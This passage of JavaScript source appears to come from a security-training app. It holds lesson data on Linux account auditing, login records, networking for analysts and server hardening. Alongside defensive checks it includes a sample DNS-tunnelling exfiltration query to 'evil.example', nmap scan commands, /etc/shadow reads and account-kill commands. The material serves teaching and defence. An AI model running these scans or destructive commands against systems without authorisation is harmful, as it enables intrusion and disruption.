-E expiry date, -d 0 force change.", "sudo chage -M 90 -W 7 alice ;  sudo chage -d 0 alice", "-d 0 makes the user choose a new password at next login."], ["passwd -l / -u / -e", "Lock, unlock or expire a password.", "sudo passwd -l alice", "Locking only blocks password logins. SSH keys still work."], ["Disable the whole account", "Lock the password and set an expiry date in the past.", "sudo usermod -L -e 1 alice", "The right choice when someone leaves or is compromised."], ["Strength rules", "Minimum length, character classes and dictionary checks, set in PAM.", "/etc/security/pwquality.conf: minlen = 14, minclass = 3", "Stops weak passwords at the moment they are set."], ["Lockout after failures", "Temporarily lock an account after repeated bad passwords.", "pam_faillock: deny=5 unlock_time=900", "Slows brute force. Watch for denial-of-service abuse."], ["Hash algorithm", "Controlled by ENCRYPT_METHOD in /etc/login.defs or PAM.", "YESCRYPT or SHA512", "Stronger hashes make stolen shadow files harder to crack."], ["SSH keys and MFA", "Use key-based login, turn off password login and add a second factor.", "PasswordAuthentication no ;  AuthenticationMethods publickey", "Passwords can be guessed or reused. Keys and MFA are much harder to steal."]]}, {"label": "sudo and logins", "tag": "ACCESS", "title": "sudo, su and who is logged in", "text": "sudo and su let a user act as another one, and Linux records every login in binary files you read with last, lastb and lastlog. Together with the auth log they answer who logged in, from where and when.", "idea": "Use sudo for single commands and keep the log. Avoid sharing the root password.", "scene": {"k": 7}, "cols": ["Does", "Example", "Why it matters"], "rows": [["/etc/sudoers, /etc/sudoers.d/", "Rules that say who may run what as whom. Edit with visudo.", "alice ALL=(ALL) ALL ;  %wheel ALL=(ALL) ALL", "Review it in every audit."], ["Group-based sudo", "Members of the sudo (Debian) or wheel (RHEL) group may use sudo.", "usermod -aG sudo alice", "Adding a person to the group is the same as giving admin rights."], ["su and sudo -i", "Switch to another user. su needs that user's password, sudo needs yours.", "su - alice ;  sudo -i ;  sudo -u www-data command", "The dash starts a full login environment."], ["who, w, users", "Who is logged in right now and what they are doing.", "who ;  w", "First command when you suspect someone is on the box."], ["last", "Login history from /var/log/wtmp: user, terminal, source, time and duration.", "last -a ;  last alice", "Shows logins from unexpected places and times."], ["lastb", "Failed login attempts from /var/log/btmp. Needs root.", "sudo lastb | head", "Reveals brute-force attempts."], ["lastlog", "The most recent login of every account.", "lastlog ;  lastlog -u alice", "Find accounts that have never or not recently logged in."], ["Authentication log", "Every sudo use, SSH login and failure.", "/var/log/auth.log (Debian) or /var/log/secure (RHEL) ;  journalctl -u ssh", "The core evidence for access reviews and incidents."]]}, {"label": "Related files", "tag": "FILES", "title": "Other files that shape accounts and logins", "text": "Several more files affect who can log in and how a session behaves. Some set limits, some decide where users are looked up and some run when a shell starts. Knowing them helps with both configuration and investigation.", "idea": "Persistence hides in startup files. Check ~/.bashrc, ~/.profile, ~/.ssh/authorized_keys and cron.", "scene": {"k": 8}, "cols": ["Does", "Example", "Why it matters"], "rows": [["/etc/shells", "The list of shells accepted as valid login shells.", "/bin/bash, /bin/sh, /usr/bin/zsh", "A shell not listed here may be refused for FTP and chsh."], ["/etc/nsswitch.conf", "The order in which users, groups and hosts are looked up.", "passwd: files systemd sss", "Explains why getent shows users that are not in /etc/passwd."], ["/etc/security/limits.conf", "Per-user limits: open files, processes, memory.", "alice hard nproc 200", "Stops runaway processes and fork bombs."], ["/etc/security/access.conf and /etc/ssh/sshd_config", "Restrict who can log in and from where.", "AllowUsers alice bob ;  DenyGroups guests", "Limits the remote login surface."], ["~/.bashrc, ~/.profile, ~/.bash_logout", "Scripts run when a shell starts or ends.", "alias, PATH changes, exported variables", "Attackers hide persistence here. Review them after an incident."], ["~/.ssh/authorized_keys", "Public keys that may log in as this user.", "ssh-ed25519 AAAA... alice@laptop", "An unknown key is silent backdoor access. Audit them."], ["/etc/subuid and /etc/subgid", "Ranges of extra user and group IDs a user may map in containers.", "alice:100000:65536", "Used by rootless Docker, Podman and user namespaces."], ["/var/log/wtmp, btmp, lastlog", "Binary login records read by last, lastb and lastlog.", "last -f /var/log/wtmp", "Do not edit them. Missing or truncated records suggest tampering."], ["/etc/pam.d/", "PAM stacks that decide how authentication works for each service.", "common-auth, common-password, sshd, sudo", "One wrong line can lock everyone out or let everyone in."]]}, {"label": "Audit", "tag": "EXPERT", "title": "Auditing and securing accounts", "text": "Run these checks on a schedule and after any incident. They find extra root users, empty passwords, forgotten accounts, risky group members and stolen keys. If an account is compromised, lock it, end its sessions, remove its keys and review what it touched.", "idea": "Detect, lock, kill sessions, remove keys, rotate secrets, then review the logs.", "scene": {"k": 9}, "cols": ["Looking for", "Command", "Why it matters"], "rows": [["Extra root accounts", "Accounts with UID 0 other than root.", "awk -F: '$3==0{print $1}' /etc/passwd", "There should be exactly one line: root."], ["Empty passwords", "Accounts that can log in with no password.", "sudo awk -F: '($2==\"\"){print $1}' /etc/shadow", "Fix immediately with passwd -l or by setting a password."], ["Accounts with login shells", "Who can actually get a shell.", "grep -vE \"nologin|false\" /etc/passwd", "Every one of them should be a known person or service."], ["Privileged group members", "Who has admin power.", "getent group sudo wheel docker adm", "Remove anyone who no longer needs it."], ["Unused accounts", "Accounts that never logged in or are very old.", "lastlog | grep \"Never\" ;  sudo lastlog -b 90", "Disable or delete old accounts."], ["Password age and expiry", "Accounts that never expire or never changed.", "sudo chage -l user ;  sudo awk -F: '$5==99999{print $1}' /etc/shadow", "Matches policy."], ["SSH keys", "Every authorized key, and when it was added.", "sudo find /home /root -name authorized_keys -exec ls -l {} +", "An unexpected key means someone can log in without a password."], ["File integrity of account files", "Verify structure and permissions.", "sudo pwck -r; sudo grpck -r; ls -l /etc/passwd /etc/shadow /etc/group /etc/gshadow", "Expected: 644, 640, 644, 640."], ["Respond to a compromise", "Lock, end sessions, remove keys, then investigate.", "sudo usermod -L -e 1 user; sudo pkill -KILL -u user; sudo rm ~user/.ssh/authorized_keys", "Preserve evidence first by copying logs and the home folder."]]}]
});

/* ---------- Networking for analysts lesson ---------- */
var NETM=[[["Level", "Beginner"], ["Model", "TCP/IP 4 layers"], ["Unit", "packet"], ["Tools", "tcpdump, ss"]], [["Level", "Beginner"], ["Show", "ip a, ip r"], ["Private", "RFC 1918"], ["Notation", "CIDR"]], [["Level", "Beginner"], ["Handshake", "3 packets"], ["Show", "ss -tulpn"], ["Range", "0 to 65535"]], [["Level", "Intermediate"], ["Tool", "dig"], ["Port", "53 UDP/TCP"], ["Cache", "TTL"]], [["Level", "Intermediate"], ["Tool", "curl -v"], ["Port", "80 and 443"], ["Visible", "IP, port, SNI"]], [["Level", "Intermediate"], ["Needs", "sudo"], ["Filter", "BPF"], ["Save", "-w file.pcap"]], [["Level", "Advanced"], ["Scan", "many ports, one source"], ["Beacon", "regular interval"], ["Exfil", "big outbound"]], [["Level", "Advanced"], ["Policy", "default deny"], ["States", "open closed filtered"], ["Logs", "flow logs"]]];
var NETN=[[["Application", "HTTP, DNS, SSH", "server", "run"], ["Transport", "TCP, UDP, ports", "gear", "ok"], ["Internet", "IP, ICMP", "cloud", "ok"], ["Link", "Ethernet, MAC, ARP", "disk", "ok"], ["Encapsulation", "headers added", "file", "ok"], ["Tools", "tcpdump, ss, curl", "key", "ok"]], [["IPv4", "a.b.c.d", "server", "run"], ["CIDR", "/24 = 256 addresses", "gear", "ok"], ["private ranges", "10, 172.16, 192.168", "lock", "ok"], ["gateway", "way out", "cloud", "ok"], ["NAT", "private to public", "shield", "ok"], ["IPv6", "128-bit", "key", "ok"]], [["SYN", "client asks", "key", "run"], ["SYN-ACK", "server agrees", "server", "ok"], ["ACK", "connection open", "shield", "ok"], ["listening", "ss -tulpn", "gear", "ok"], ["established", "ss -tan", "file", "ok"], ["UDP", "no handshake", "cloud", "ok"]], [["A / AAAA", "name to IP", "server", "run"], ["CNAME", "alias", "file", "ok"], ["MX", "mail servers", "cloud", "ok"], ["TXT", "free text, SPF", "file", "ok"], ["NS", "name servers", "gear", "ok"], ["PTR", "IP to name", "key", "ok"]], [["GET / POST", "methods", "file", "run"], ["200 / 301", "success, redirect", "server", "ok"], ["401 / 403 / 404", "denied, missing", "shield", "ok"], ["500 / 502", "server problems", "gear", "bad"], ["headers", "Host, User-Agent", "key", "ok"], ["SNI", "name before TLS", "lock", "ok"]], [["tcpdump -i", "pick interface", "gear", "run"], ["filters", "host, port, tcp", "shield", "ok"], ["-w / -r", "write, read file", "file", "ok"], ["-nn", "no name lookups", "key", "ok"], ["-c 20", "limit packets", "clock", "ok"], ["Wireshark", "visual analysis", "server", "ok"]], [["port scan", "many SYN, few ACK", "shield", "bad"], ["brute force", "many conns to :22", "key", "bad"], ["beaconing", "fixed interval", "clock", "bad"], ["exfiltration", "large outbound", "cloud", "bad"], ["normal", "handshake then data", "server", "run"], ["DNS tunnel", "long names", "file", "bad"]], [["open", "a service answers", "server", "run"], ["closed", "RST returned", "file", "ok"], ["filtered", "dropped silently", "shield", "ok"], ["stateful", "tracks connections", "gear", "ok"], ["flow logs", "src, dst, port, bytes", "cloud", "ok"], ["NAT", "rewrites addresses", "key", "ok"]]];
var NETC=["Application, transport, internet, link", "192.168.1.0/24 = .0 to .255", "SYN, SYN-ACK, ACK, then data", "Resolver asks root, TLD, then authoritative", "HTTPS hides content, not who you talk to", "Capture narrow, save, analyse later", "Learn the shape of each attack", "Default deny, log the drops"];
function NETMetrics(s){return NETM[s.k].map(function(r){return [r[0],r[1],'ok']})}
function drawNET(s){
  IOY=70;var o='',q=Qnew(),k=s.k,N=NETN[k],xs=[0.4,4.9,9.4],n=N.length,ys=n<=3?[2.6]:[0.2,5.2];
  N.forEach(function(d,i){var r=n<=3?0:(i<3?0:1),c=i%3;o+=fnode(q,n<=3?xs[i]:xs[c],ys[r],d[0],d[3],d[2],d[1])});
  o+=chip(330,30,NETC[k],null);
  return Qflush(q)+o;
}
LESSONS.push({
  id:'netsec',icon:'server',parts:[["server", {}, "Host", "A machine with an IP address and listening ports."], ["cloud", {}, "Network", "Routers, firewalls and NAT between hosts."], ["file", {"t": "doc"}, "Packet", "A header plus data. tcpdump shows the headers."], ["shield", {}, "Firewall", "Allows or drops traffic by address, port and protocol."]],name:'Networking for analysts',
  blurb:"The network knowledge a security analyst uses every day: layers, IP and ports, TCP, DNS, HTTP and TLS, tcpdump, attack shapes in captures and firewalls.",
  legend:[["c-req", "current topic"], ["c-res", "related"], ["c-bad", "attack pattern"]],
  draw:drawNET,metrics:NETMetrics,
  steps:[{"label": "Layers", "tag": "MODEL", "title": "The layers every packet crosses", "text": "Network data is wrapped layer by layer. An analyst reads the same event at different layers: a MAC address on the link, an IP address on the internet layer, a port at the transport layer and a request in the application. Knowing which layer a tool shows tells you what it can and cannot see.", "idea": "Each layer adds a header on the way out and strips it on the way in. Logs exist at every layer.", "scene": {"k": 0}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Application", "What programs say to each other.", "HTTP GET /login, DNS query, SSH, SMTP", "Web, DNS and mail logs live here."], ["Transport", "Delivers data between two programs using ports. TCP is reliable, UDP is fast and unreliable.", "TCP 443, UDP 53", "Port scans and connection floods are seen here."], ["Internet", "Addresses and routing between networks.", "IPv4 10.0.0.5, IPv6, ICMP ping", "Firewalls filter and NAT rewrites here."], ["Link", "Delivery on the local network using MAC addresses.", "Ethernet, Wi-Fi, ARP", "ARP spoofing and rogue devices are link-layer problems."], ["Encapsulation", "Each layer wraps the data from the layer above.", "Ethernet frame holds an IP packet holds a TCP segment holds HTTP", "A capture shows every header, so you can read all layers."], ["OSI versus TCP/IP", "OSI has seven layers, TCP/IP four. People mix the names.", "L3 = IP, L4 = TCP/UDP, L7 = application", "Firewall products talk about L3, L4 and L7 rules."]]}, {"label": "IP", "tag": "ADDRESSING", "title": "IP addresses, subnets and routes", "text": "An IPv4 address has four numbers. A prefix such as /24 says how many leading bits are the network, so 192.168.1.0/24 holds 192.168.1.0 to 192.168.1.255. Private ranges are not routed on the internet and are reached through NAT. As an analyst, the first question about any address is: internal or external?", "idea": "10.0.0.0/8, 172.16.0.0/12 and 192.168.0.0/16 are private. Everything else public is external.", "scene": {"k": 1}, "cols": ["Means", "Example", "Why it matters"], "rows": [["IPv4 and CIDR", "The prefix length is the number of network bits.", "10.0.0.0/8 (16.7M), /16 (65k), /24 (254 hosts), /32 (one host)", "Scoping an alert means knowing the range an address belongs to."], ["Private ranges", "Not routed on the public internet.", "10.0.0.0/8, 172.16.0.0/12, 192.168.0.0/16", "An internal address attacking you means a compromised host inside."], ["Special addresses", "Loopback, link-local and unspecified.", "127.0.0.1, 169.254.0.0/16, 0.0.0.0, 169.254.169.254 (cloud metadata)", "The metadata address is a target in cloud SSRF attacks."], ["Default gateway and routes", "Where packets go when no better route exists.", "ip route   default via 192.168.1.1 dev eth0", "A wrong route sends traffic to the wrong place or nowhere."], ["NAT", "The router rewrites private source addresses to its public one.", "Many laptops appear as one public IP", "Logs on the internet side show only the NAT address."], ["Commands", "Show addresses and routes.", "ip -br a   ip r   ip route get 8.8.8.8", "Quick facts about a host."], ["IPv6", "128-bit addresses written in hex with colons.", "2001:db8::1, ::1 (loopback), fe80:: (link-local)", "Do not forget IPv6 in firewall rules and logs."]]}, {"label": "Ports and TCP", "tag": "TRANSPORT", "title": "Ports, TCP handshake and connection states", "text": "A port number picks the program on a host. TCP sets up a connection with three packets: SYN, SYN-ACK, ACK. UDP just sends. ss shows which ports are listening and which connections exist, so it is the first command to run on a suspect Linux server.", "idea": "Listening ports are your attack surface. Unknown listener or unknown outbound connection: investigate.", "scene": {"k": 2}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Well-known ports", "Standard services use fixed ports.", "22 SSH, 25 SMTP, 53 DNS, 80 HTTP, 443 HTTPS, 3389 RDP, 445 SMB, 3306 MySQL, 5432 PostgreSQL", "A service on a strange port, or SMB/RDP exposed to the internet, deserves attention."], ["TCP three-way handshake", "SYN from client, SYN-ACK from server, ACK from client.", "Flags: S, S., .", "A flood of SYN with no ACK is a SYN scan or SYN flood."], ["TCP flags", "SYN start, ACK acknowledge, FIN finish, RST abort, PSH push.", "RST in reply to SYN = port closed", "Flags reveal what a scanner is doing."], ["UDP", "No handshake, no delivery guarantee.", "DNS, NTP, DHCP, syslog, VPNs", "Source addresses are easy to spoof, which UDP amplification attacks abuse."], ["ss command", "Sockets and their owners.", "sudo ss -tulpn   ss -tan state established", "-p shows the program. Look for unexpected listeners and connections."], ["Connection states", "LISTEN, ESTABLISHED, TIME-WAIT, SYN-RECV and others.", "ss -s", "Many SYN-RECV means a half-open flood."], ["Which process owns it", "From a port to a program.", "sudo lsof -i :443   sudo ss -tulpn | grep :443", "Link a suspicious connection to a process, then to its file."]]}, {"label": "DNS", "tag": "NAMES", "title": "DNS: how names become addresses", "text": "DNS turns names into addresses. A client asks a resolver, which asks the root, then the top-level domain, then the authoritative server. Almost everything starts with a DNS lookup, so DNS logs are a goldmine for analysts: they show which names a host tried, even when the connection was blocked.", "idea": "Look for very long names, rare domains, many NXDOMAIN answers and regular lookups of the same name.", "scene": {"k": 3}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Record types", "A and AAAA give addresses, CNAME an alias, MX mail servers, TXT text such as SPF, NS name servers, PTR reverse names.", "dig example.com A   dig example.com MX   dig -x 8.8.8.8", "Knowing the type tells you what an attacker or admin is changing."], ["Resolution path", "Resolver cache, then root, TLD, authoritative server. Results are cached for the TTL.", "dig +trace example.com", "A short TTL can mean fast-flux, but also normal CDN use."], ["dig and nslookup", "Ask a specific server and read the full answer.", "dig @1.1.1.1 example.com   nslookup example.com", "Use another resolver to compare answers."], ["Local settings", "Where a Linux host looks first.", "/etc/hosts, /etc/resolv.conf, /etc/nsswitch.conf, resolvectl status", "A planted /etc/hosts line is a classic redirect trick."], ["Attack: DNS tunnelling", "Data hidden in long subdomains or TXT answers.", "aGVsbG8gd29ybGQ.evil.example TXT", "Look for long random labels and unusual query volume to one domain."], ["Attack: DGA and typosquats", "Malware generates many random domains. Typosquats imitate real names.", "xjq8kz1p.biz   paypa1.com", "Many NXDOMAIN answers in a row is a strong signal."], ["Defences", "Log queries, use a filtering resolver, block known-bad domains.", "Sinkhole, response policy zones, DNS over TLS", "Central DNS logs make hunts quick."]]}, {"label": "HTTP and TLS", "tag": "WEB", "title": "HTTP, status codes and what encryption hides", "text": "HTTP is a request with a method and a path, and a reply with a status code. Over HTTPS the content is encrypted, but an observer still sees the destination IP, the port, the timing and usually the server name. Analysts rely on server logs and proxies to see the content.", "idea": "Status codes tell the story: 2xx fine, 3xx redirect, 4xx the client did something wrong, 5xx the server failed.", "scene": {"k": 4}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Methods", "What the client wants to do.", "GET read, POST send, PUT replace, DELETE remove, HEAD headers only", "Unexpected PUT or DELETE on a public site is suspicious."], ["Status codes", "The result of a request.", "200 OK, 301 moved, 401 unauthenticated, 403 forbidden, 404 not found, 429 slow down, 500 server error", "Many 401 or 403 from one IP means guessing. Many 404 means scanning."], ["Headers", "Extra details on each request and response.", "Host, User-Agent, Cookie, Authorization, Content-Type, Set-Cookie", "User-Agent strings such as sqlmap or nikto identify scanners."], ["curl for testing", "Make a request and see everything.", "curl -v https://example.com   curl -I https://example.com   curl -k (skips verification, avoid)", "Reproduce what a client or attacker would see."], ["What TLS hides", "Encrypts the content, not the endpoints.", "Hidden: URL path, headers, body. Visible: IPs, port, SNI, sizes, timing", "Without the keys you analyse metadata, or use server logs."], ["Cookies and sessions", "Browsers prove who they are with a cookie.", "Set-Cookie: sid=...; HttpOnly; Secure; SameSite=Lax", "A stolen cookie lets someone act as the user."], ["Proxies and CDNs", "The source IP in your log may be the proxy.", "X-Forwarded-For, X-Real-IP", "Make sure logs record the real client address."]]}, {"label": "tcpdump", "tag": "CAPTURE", "title": "Capturing traffic with tcpdump", "text": "tcpdump records packets from an interface. You choose what to keep with a filter, and you can save to a file and open it later in Wireshark. Capture only what you need and keep captures protected, because they can contain passwords and personal data.", "idea": "Start narrow: one host, one port, a few packets. Use -nn so names and ports are not resolved.", "scene": {"k": 5}, "cols": ["Does", "Example", "Why it matters"], "rows": [["Basic capture", "Listen on one interface without name lookups.", "sudo tcpdump -i eth0 -nn -c 20", "-c stops after 20 packets so you do not flood the screen."], ["Filter by host and port", "Keep only matching packets (BPF filters).", "sudo tcpdump -i eth0 host 203.0.113.7 and port 22", "Narrow captures are faster and safer."], ["Protocols", "Match tcp, udp, icmp.", "sudo tcpdump -nn icmp   sudo tcpdump -nn udp port 53", "DNS is udp port 53. Pings are icmp."], ["Show content", "Print payload as text or hex.", "sudo tcpdump -nn -A port 80   sudo tcpdump -nn -X port 80", "Plain HTTP shows requests. HTTPS does not."], ["Save and read", "Write a capture file and read it back.", "sudo tcpdump -i eth0 -w web.pcap port 443   tcpdump -nn -r web.pcap", "Keep evidence and analyse it on another machine."], ["Useful filters", "Combine with and, or, not.", "tcp[tcpflags] & tcp-syn != 0   not port 22   net 10.0.0.0/8", "Remove your own SSH noise with not port 22."], ["Wireshark display filters", "Filters in the GUI use a different syntax.", "ip.addr==203.0.113.7   tcp.port==22   dns   http.request", "Do not mix BPF (capture) and display filters."], ["Handle with care", "Captures can contain secrets.", "chmod 600 web.pcap", "Treat a pcap as sensitive data. Capture only with permission."]]}, {"label": "Reading a capture", "tag": "ANALYSIS", "title": "Patterns that reveal an attack", "text": "Attacks have shapes. A port scan is many SYN packets to many ports with few completed connections. Brute force is many short connections to one service. Beaconing is a small packet at a fixed interval. Exfiltration is a large outbound transfer. Learn the shapes and you can spot them in a capture or a flow log.", "idea": "Count, group and time. Top talkers, top ports and the interval between events answer most questions.", "scene": {"k": 6}, "cols": ["Looks like", "Meaning", "Why it matters"], "rows": [["Normal", "SYN, SYN-ACK, ACK, request, reply, FIN.", "One completed connection per request", "Baseline for comparison."], ["Port scan", "One source sends SYN to many ports or hosts. Closed ports answer RST.", "nmap -sS, masscan", "Reconnaissance. Block the source and check what was open."], ["Brute force", "Many connections or login attempts to one service from one or few sources.", "Hundreds of connections to port 22 or POSTs to /login", "Matches failed-login logs on the target."], ["Beaconing", "A small connection at a regular interval, such as every 60 seconds with slight jitter.", "Same destination, same size, same gap", "Typical command-and-control (C2) check-in. Plot timing to see it."], ["Exfiltration", "A large or unusual outbound transfer, often at night or to a rare destination.", "GBs to a cloud storage address, long DNS queries", "Compare with the usual outbound volume per host."], ["Lateral movement", "An internal host connects to many internal hosts on SMB, RDP or SSH.", "Workstation touching dozens of servers", "Normal clients rarely do that."], ["Quick commands", "Top talkers and ports from a capture.", "tcpdump -nn -r f.pcap | awk '{print $3}' | sort | uniq -c | sort -nr | head", "Start with counts, then dig into the top entries."]]}, {"label": "Firewalls and flows", "tag": "CONTROL", "title": "Firewalls, port states and flow logs", "text": "Firewalls allow or block by address, port and protocol. A stateful firewall remembers connections, so replies to allowed requests are let in automatically. A port scan reports three states: open (a service answers), closed (the host answers RST) and filtered (nothing answers, so a firewall is probably dropping it). Flow logs record who talked to whom without the content.", "idea": "Default deny inbound, allow only what is needed, and log the drops.", "scene": {"k": 7}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Stateless versus stateful", "Stateless filters each packet alone. Stateful tracks the connection.", "Allow outbound, replies come back automatically", "Stateful rules are simpler and safer."], ["Default policy", "What happens when no rule matches.", "Default deny inbound, allow outbound", "Allow-lists beat block-lists."], ["Port states in nmap", "open, closed, filtered.", "nmap -sS -p 1-1024 host", "Use it only on systems you are authorised to test."], ["Linux firewalls", "Front ends for the kernel packet filter.", "ufw (Ubuntu), firewalld (RHEL), nftables, iptables", "Learn at least one well."], ["Cloud equivalents", "Security groups and network ACLs.", "AWS security group: allow 443 from anywhere, 22 from office only", "A world-open SSH rule (0.0.0.0/0) is a common finding."], ["Flow logs", "A record per connection: source, destination, ports, protocol, bytes, action.", "VPC Flow Logs, NetFlow, Zeek conn.log", "Great for finding scans and exfil without full captures."], ["Segmentation", "Split the network so a breach cannot reach everything.", "Web tier, app tier, database tier, admin network", "Limits lateral movement."]]}]
});

/* ---------- Linux hardening lesson ---------- */
var HRDM=[[["Level", "Intermediate"], ["Tool", "lynis"], ["Goal", "less surface"], ["Rule", "least privilege"]], [["Level", "Beginner"], ["Debian", "apt"], ["RHEL", "dnf"], ["Auto", "unattended-upgrades"]], [["Level", "Intermediate"], ["File", "sshd_config"], ["Test", "sshd -t"], ["Reload", "systemctl reload ssh"]], [["Level", "Intermediate"], ["Ubuntu", "ufw"], ["RHEL", "firewalld"], ["Kernel", "nftables"]], [["Level", "Intermediate"], ["Edit", "visudo"], ["Check", "awk on passwd"], ["Aging", "chage"]], [["Level", "Advanced"], ["File", "/etc/fstab"], ["Find", "find -perm"], ["umask", "027"]], [["Level", "Advanced"], ["Audit", "auditctl, ausearch"], ["Integrity", "AIDE"], ["Logs", "/var/log"]], [["Level", "Advanced"], ["SELinux", "getenforce"], ["AppArmor", "aa-status"], ["Scan", "oscap, lynis"]]];
var HRDN=[[["Inventory", "what runs", "server", "run"], ["Remove", "unused services", "gear", "ok"], ["Patch", "updates", "shield", "ok"], ["Restrict", "access", "lock", "ok"], ["Monitor", "logs, audit", "file", "ok"], ["Verify", "re-scan", "key", "ok"]], [["apt update", "refresh lists", "cloud", "run"], ["apt upgrade", "install updates", "server", "ok"], ["unattended", "auto security", "gear", "ok"], ["dnf update", "RHEL family", "server", "ok"], ["needrestart", "restart services", "clock", "ok"], ["reboot", "new kernel", "key", "ok"]], [["keys only", "no passwords", "key", "run"], ["no root", "PermitRootLogin no", "shield", "ok"], ["AllowUsers", "who may log in", "lock", "ok"], ["sshd -t", "test config", "gear", "ok"], ["fail2ban", "block repeats", "server", "ok"], ["2FA", "extra proof", "key", "ok"]], [["default deny", "inbound", "shield", "run"], ["allow 22", "SSH rule", "key", "ok"], ["allow 443", "web", "server", "ok"], ["limit", "rate limit SSH", "clock", "ok"], ["logging", "record drops", "file", "ok"], ["review", "status rules", "gear", "ok"]], [["lock", "passwd -l", "lock", "run"], ["sudoers", "visudo", "key", "ok"], ["UID 0", "only root", "shield", "ok"], ["empty pw", "find them", "file", "bad"], ["aging", "chage", "clock", "ok"], ["PAM", "password rules", "gear", "ok"]], [["/tmp", "noexec,nosuid", "file", "run"], ["/home", "nodev", "file", "ok"], ["SUID", "find them", "shield", "bad"], ["world-writable", "find them", "lock", "bad"], ["umask", "027", "key", "ok"], ["/etc/fstab", "mount rules", "gear", "ok"]], [["journald", "system logs", "file", "run"], ["rsyslog", "forward", "cloud", "ok"], ["auditd", "audit rules", "shield", "ok"], ["AIDE", "file hashes", "key", "ok"], ["logrotate", "keep history", "clock", "ok"], ["central", "remote copy", "server", "ok"]], [["sysctl", "kernel settings", "gear", "run"], ["SELinux", "RHEL family", "shield", "ok"], ["AppArmor", "Ubuntu", "shield", "ok"], ["OpenSCAP", "compliance scan", "file", "ok"], ["lynis", "re-audit", "key", "ok"], ["checklist", "keep going", "clock", "ok"]]];
var HRDC=["Measure, reduce, restrict, monitor", "Patch fast, reboot when needed", "Test sshd -t before reload", "Allow SSH first, then enable", "Only root has UID 0", "noexec, nosuid, nodev on data mounts", "Ship logs off the host", "Keep MAC enforcing"];
function HRDMetrics(s){return HRDM[s.k].map(function(r){return [r[0],r[1],'ok']})}
function drawHRD(s){
  IOY=70;var o='',q=Qnew(),k=s.k,N=HRDN[k],xs=[0.4,4.9,9.4],n=N.length,ys=n<=3?[2.6]:[0.2,5.2];
  N.forEach(function(d,i){var r=n<=3?0:(i<3?0:1),c=i%3;o+=fnode(q,n<=3?xs[i]:xs[c],ys[r],d[0],d[3],d[2],d[1])});
  o+=chip(330,30,HRDC[k],null);
  return Qflush(q)+o;
}
LESSONS.push({
  id:'hardening',icon:'shield',parts:[["server", {}, "Server", "The Linux host being protected."], ["shield", {}, "Controls", "Firewall, SELinux or AppArmor and permissions."], ["key", {}, "Access", "Keys, sudo rules and accounts."], ["file", {"t": "doc"}, "Logs", "Evidence of what happened."]],name:'Linux hardening',
  blurb:"Reduce the attack surface of a Linux server: patching, SSH, firewall, accounts, mount options, auditing, sysctl and mandatory access control.",
  legend:[["c-req", "current topic"], ["c-res", "related"], ["c-bad", "risk"]],
  draw:drawHRD,metrics:HRDMetrics,
  steps:[{"label": "Mindset", "tag": "BASICS", "title": "Hardening: shrink the attack surface", "text": "Hardening means removing what you do not need and locking down what remains. Every running service, open port, user account and installed package is something an attacker can use. Start by measuring, then fix the highest risks first, and record every change.", "idea": "Least privilege, least functionality, defence in depth. Test changes on a copy, keep a way back.", "scene": {"k": 0}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Attack surface", "Everything reachable or exploitable.", "Open ports, services, accounts, packages", "Smaller surface means fewer ways in."], ["Baseline", "A known good secure configuration to compare against.", "CIS Benchmarks, vendor guides, distribution hardening guides", "Gives you a checklist others agree on."], ["Audit first", "Measure before changing.", "sudo lynis audit system", "Gives a score and a prioritised list."], ["Services", "See what is running and enabled.", "systemctl list-units --type=service --state=running   systemctl list-unit-files --state=enabled", "Disable what you do not need."], ["Ports", "Find listeners.", "sudo ss -tulpn", "Each listener should have an owner and a reason."], ["Packages", "Remove unused software.", "apt list --installed | wc -l   sudo apt purge telnetd", "Fewer packages, fewer vulnerabilities."], ["Change control", "Write down and test each change.", "Snapshot first, change one thing, check, document", "Hardening can break applications, so go step by step."]]}, {"label": "Patching", "tag": "UPDATES", "title": "Keeping software up to date", "text": "Most breaches use known flaws that already have a fix. Patch the operating system, libraries and applications on a schedule, and apply security updates fast. Automatic security updates are a sensible default on most servers, with a reboot plan for kernel updates.", "idea": "Known vulnerability plus no patch is the easiest way in.", "scene": {"k": 1}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Debian and Ubuntu", "Refresh and apply updates.", "sudo apt update && sudo apt upgrade", "Run regularly."], ["RHEL, Fedora, Alma", "Use dnf.", "sudo dnf upgrade --security", "The --security flag limits to security fixes."], ["Automatic updates", "Install security updates unattended.", "sudo apt install unattended-upgrades   sudo dpkg-reconfigure unattended-upgrades", "Closes known holes without waiting for a person."], ["What is pending", "List upgradable packages.", "apt list --upgradable", "Shows how far behind you are."], ["Restarts", "New libraries need the service restarted; a new kernel needs a reboot.", "sudo needrestart   cat /var/run/reboot-required", "An old process may still use a vulnerable library."], ["Kernel version", "Check what is running.", "uname -r", "Compare with the latest security release."], ["Trusted sources", "Only use signed repositories.", "Check /etc/apt/sources.list.d/", "Untrusted repositories are a supply-chain risk."]]}, {"label": "SSH", "tag": "REMOTE ACCESS", "title": "Hardening SSH", "text": "SSH is the main door to most Linux servers, and it is attacked all day. Use key-based login, disable password login and direct root login, limit who can connect, and always test the configuration before reloading so you do not lock yourself out.", "idea": "Keep a second session open while you change sshd_config. Test with sshd -t, then reload.", "scene": {"k": 2}, "cols": ["Setting", "Example", "Why it matters"], "rows": [["Config file", "Server settings and a drop-in folder.", "/etc/ssh/sshd_config   /etc/ssh/sshd_config.d/*.conf", "Back it up before editing."], ["Disable passwords", "Only keys can log in.", "PasswordAuthentication no", "Stops password guessing. Make sure your key works first."], ["No root login", "Log in as a normal user and use sudo.", "PermitRootLogin no", "The root name is the first one attackers try."], ["Limit users", "Only listed accounts may connect.", "AllowUsers athul deploy", "Blocks forgotten accounts."], ["Reduce guessing", "Fewer tries per connection.", "MaxAuthTries 3   LoginGraceTime 30", "Slows brute force."], ["Test and reload", "Check syntax then apply without dropping sessions.", "sudo sshd -t && sudo systemctl reload ssh", "A typo can lock you out, so test first."], ["Keys", "Create strong keys and protect them with a passphrase.", "ssh-keygen -t ed25519   chmod 600 ~/.ssh/id_ed25519", "Private keys must never be shared."], ["Fail2ban", "Bans addresses with many failures.", "sudo apt install fail2ban   sudo fail2ban-client status sshd", "Cuts log noise and brute force."]]}, {"label": "Firewall", "tag": "NETWORK", "title": "Host firewalls: ufw, firewalld, nftables", "text": "A host firewall decides which connections may reach the machine. The safe pattern is default deny 